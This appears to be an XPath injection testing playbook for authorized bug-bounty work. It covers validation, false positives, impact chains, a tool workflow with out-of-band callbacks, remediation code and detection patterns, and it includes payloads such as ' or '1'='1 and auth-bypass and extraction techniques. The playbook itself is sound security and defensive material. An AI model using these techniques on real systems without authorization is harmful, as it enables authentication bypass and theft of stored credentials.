## Tooling and lab

```bash
# libxml2
xmllint --xpath "//user[name='alice']" users.xml

# Java
# XPathFactory.newInstance().newXPath().evaluate(expr, doc)

# Python lxml
python -c "from lxml import etree; print(etree.XPath(\"//user[name='alice']\")(etree.parse('users.xml')))"
```

Use a small XML file with two users and a role attribute. Test the predicate break and the
boolean oracle against the lab before a live target, and keep a control expression that cannot
match.

## Validation

A verdict is valid only with all five:

1. **Paired control.** The injected request and one that differs only in the quote or the boolean,
   returning the normal result. Same endpoint, body, headers and session.
2. **Repetition.** Three samples per branch for a status or length oracle; ten for timing. A
   single difference is a lead.
3. **Execution or identity proof.** For bypass, a session that reaches a page or action belonging
   to the victim. For extraction, the recovered value and the oracle sequence.
4. **Reflection type recorded.** Number, string, node set or boolean, because the claim depends on
   which one the endpoint evaluates.
5. **Falsifiable negative.** "Not injectable" only after the probe matrix ran with controls, with
   the test that would change the verdict stated (`vendor-026`).

Show the raw XML or node if the application returns it. A boolean difference alone is a lead, not
a finding.

## False positives

- **Empty result is not injection.** A namespace mismatch or an invalid path returns empty
  without an error. Use `local-name()` and a control node.
- **Generic login failure.** Both the valid and invalid user return the same page; the quote error
  may come from a WAF or a different parser.
- **XML parser error, not XPath.** A malformed XML body can produce an error before XPath runs.
  Keep the XML well-formed and change only the expression.
- **Template or SQL behind the endpoint.** The quote may reach SQL, not XPath. Confirm the error
  names an XPath engine before claiming this class.
- **Cached or static response.** Repeat with a cache-busting parameter and a fresh session.
- **XPath 2.0 claim on a 1.0 engine.** `doc()` is a syntax error on 1.0; do not report file read
  from a 1.0 parser.

## Chain to impact

- **XPath auth bypass -> admin action.** Use the bypass on an internal login, then show an
  admin-only request. The action is the proof.
- **XPath extraction -> credential reuse.** XML stores often contain password hashes or reset
  tokens; a recovered token can become account takeover.
- **XPath 2.0 file read -> secret exposure.** Read a config or key file, then use it against
  another service. Keep the second use authorized.
- **XPath injection -> XXE.** If the parser expands external entities, the XPath error can confirm
  file existence; the XXE file is the proof.

Impact ceiling: authentication bypass when the predicate gates a session; enumeration and
extraction of XML-stored data (usernames, roles, emails, tokens, configuration values); file read
or SSRF when the engine is XPath 2.0+ and `doc()`, `collection()`, or `unparsed-text()` is
enabled; XML external entity expansion when the parser allows it, which is XXE and a separate
class with its own proof.

It does not reach code execution by itself. RCE claims need XSLT extension functions, a
deserialization sink, or a second vulnerability. Most XPath injection findings are high when they
bypass auth and medium when they only enumerate a non-sensitive XML file.

## Evidence bar

A triager accepts this class only with:

1. The exact request containing the expression or the injected predicate.
2. A control request with the quote removed or the boolean flipped, returning the normal result.
3. For auth bypass, a session that reaches a page or action belonging to the victim, not just
   "login succeeded".
4. For blind extraction, the recovered value and the oracle sequence: queries, responses, and the
   inferred string.
5. For file read or OOB, the bytes or callback and the engine identification that makes the
   function reachable.

## Platform execution path

1. `chain-building` with `vulnclass="xpath-injection"` for the class skeleton and the proof
   bar before the round.
2. `program_intel` with `action="scope"`, `platform` (`hackerone` or `bugcrowd`) and `handle` to
   confirm the host and sink are in scope; `action="detail"` when severity is contested.
3. `traffic_search` with `host`, `contains` (`search`, `report`, `/ws/`) and `body_contains`
   (`xpath`, `count(`, `alice'`) to reuse the request that already reached the sink;
   `traffic_get` with the row `id` for the raw pair; `traffic_blob` with `hash` when truncated.
4. `obsidra_test_account` with `action="plan"` then `action="register"` when the predicate gates
   a session; two identities so the bypass proves another principal's data, `reveal=true` only
   for the control credential.
5. `oob_create` for Test 8 SSRF only: mint with a `purpose`, embed `url` in the
   `unparsed-text(...)` payload, then read `oob_hits` with `token`, `after_id` and
   `wait_seconds`. A callback proves the fetch; it does not prove which engine ran it.
6. `record_fact` per verdict: `summary` is the conclusion, `detail` the matrix row and payloads,
   `evidence` the one line with the observed response, `confidence` `observed` or `inferred`.
7. `report_finding` with `vulnclass="xpath-injection"`, a `name` title (class plus endpoint and
   parameter, at most 96 characters), `severity`, `summary`, `evidence`, `description` (root
   cause), `impact` (the node, data or session reached) and `remediation`.
8. `bind_finding_traffic` with the standalone `finding_id` from `report_finding` and
   `traffic_refs` roles `baseline`, `proof`, `verification` or `supporting`; then
   `get_finding_traffic` for the latest version and `update_finding_report` with the version
   actually read.
9. `honeypot_check` before an extraction loop on an unfamiliar host; `prove_goal` or `goal_met`
   only when the chain reaches data or a session, not when an oracle moves.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-014` | A server-evaluated filter grammar that is never restricted becomes a data selector: drop clauses, substitute operators, widen values, enumerate every endpoint that accepts the same parameter, and never count your own record as a leak. This is the model for predicate widening and the result-set discipline in Tests 2 and 7. |
| `synack-041` | An endpoint whose query string reflects engine tokens and returns engine-specific errors is an evaluator, not a viewer; arithmetic proves evaluation only, and engine errors identify the language. This is the XPath expression-injection fingerprint in Test 7 and the reason `count()` is a proof step, not impact. |
| `synack-005` | XML parsing surfaces are inventoried one consumer at a time, parser configuration governs file and network primitives, and a 200 with the payload echoed does not prove the primitive ran. This separates XPath evaluation from `doc()` file read and from XXE, and is the gate in Test 8. |
| `synack-020` | A filter at one parse site does not protect a second parse site, and saved data must be retrievable, so the retrieval consumer is where the primitive becomes impact. This is the basis of Test 10. |
| `vendor-012` | Canonicalization is a second parser: the same XML document means different things to different parsers, and the defender must know which element the consumer reads. For this class it explains prefix and namespace differentials and why the engine and consumer must be identified before a namespace-agnostic claim. |
| `given-004` | A rejection is not disproof, and execution must not be assumed from a rejection either. This is why an XPath error is recorded as parser reachability and the escaped or letter control decides whether the quote mattered. |
| `vendor-026` | A deferred "probably not exploitable" is not judgement unless it states the test that would change the verdict. This is the standard a negative XPath parameter must meet. |
| `synack-057` | Client-side validation is not validation, and a payload must survive the structured-field syntax to be delivered. For this class the transport is XML well-formedness and entity encoding, which is why Test 9 changes transport before characters. |

## Disclosed anchors

- CWE-643: Improper Neutralization of Data within XPath Expressions.
- OWASP WSTG-INPV-07: Testing for XML Injection (covers XPath injection).
- OWASP XML External Entity Prevention Cheat Sheet: parser configuration that also affects XPath
  evaluation.

No public program report with a verifiable id was available when this file was written. The
probes and proof patterns are practitioner experience plus the corpus records named above, not a
citation to a specific bounty.

## Failure modes and stop rules

- **Precompiled expressions.** The application compiles the XPath with a variable resolver and
  binds the input; the quote is data, not syntax.
- **Escaping.** A quote is replaced with `&apos;` or rejected by validation. The control returns
  the normal result.
- **XPath 1.0 engine.** File-read and network functions are unavailable.
- **Errors suppressed.** A blind oracle still works if you can measure timing or response size;
  if neither changes, stop.
- **Rate limits and lockout.** Auth probes can lock the test account. Use a dedicated account and
  a small budget.
- **WAF.** Quotes, parentheses and function names may be blocked. Test the body and encoded forms
  before giving up.

When not to use this file: the backend is SQL, JSON, or a key-value store; the input is bound as
an XPath variable and never concatenated; the XML document contains no security-relevant data and
the expression is not attacker-controlled; the program excludes authentication testing or account
enumeration; or the only reachable document is a static test fixture.

## Expression construction review

When source or a captured client is available:

- Find every `XPath.evaluate` or `compile` call.
- Check whether the value is a variable or a concatenated string.
- Check whether `document()` is enabled.
- Check whether the engine is 1.0 or 2.0+.
- Check whether the error is returned to the user.

A bound variable is the fix; a quote in a concatenated string is the bug.

## Remediation and detection engineering

Remediation:

- Bind values as XPath variables; never concatenate the expression.
- Use a compiled XPath with a variable resolver.
- Disable `document()` and external functions.
- Return a generic error; log the expression server-side.
- Add a regression test with `' or '1'='1`.

```java
XPathExpression expr = xpath.compile("//user[name=$name]");
expr.setXPathVariableResolver(name -> userInput);
```

```python
tree.xpath("//user[name=$name]", name=user_input)
```

Both bind the value; neither concatenates the expression.

Detection engineering:

- An XPath error with a quote or a function name in the response.
- A login request with `'`, `)`, or `or 1=1` in a username.
- A search parameter that returns a different count for a boolean payload.
- A Java or .NET stack trace with `XPathExpression` or `XPathException`.
- A response time that grows with a substring payload.

## Document stores

- `users.xml`, `accounts.xml`, and `config.xml` are common stores.
- A SAML metadata file can be queried with XPath.
- A SOAP body may contain an XPath expression.
- A report template may evaluate XPath against an XML feed.

The store tells you what data is reachable. A config file may contain a key; a users file may
contain a hash.

## Case shapes

- **Legacy login.** A Java app stores users in `users.xml` and evaluates
  `//user[username='<input>' and password='<input>']`; a quote bypasses auth.
- **SOAP service.** A SOAP operation takes an XPath filter; a crafted filter returns every node in
  the document.
- **Report filter.** A reporting UI builds an XPath from a date range; a payload reads a different
  node.
- **Config lookup.** A feature flag is selected by an XPath expression; a quote returns the admin
  flag.

## Operator checklist

1. Identify the XML store and the expression.
2. Send a quote and a control, then a boolean and a count.
3. Test a substring oracle if blind.
4. Confirm the data or the auth bypass.
5. Record the expression, the engine and the document.
6. Stop at one proof.

## Summary

The class is one construction defect with three positions: a value inside a predicate literal, a
whole expression taken from a parameter, or a node name taken from a parameter. Prove the parser
with a quote and a letter control, prove the oracle with a count or a boolean pair, identify the
engine before any file or network claim, and stop at one recovered value or one bypassed principal.
Namespaces explain most empty results, and a bound variable explains most negatives.
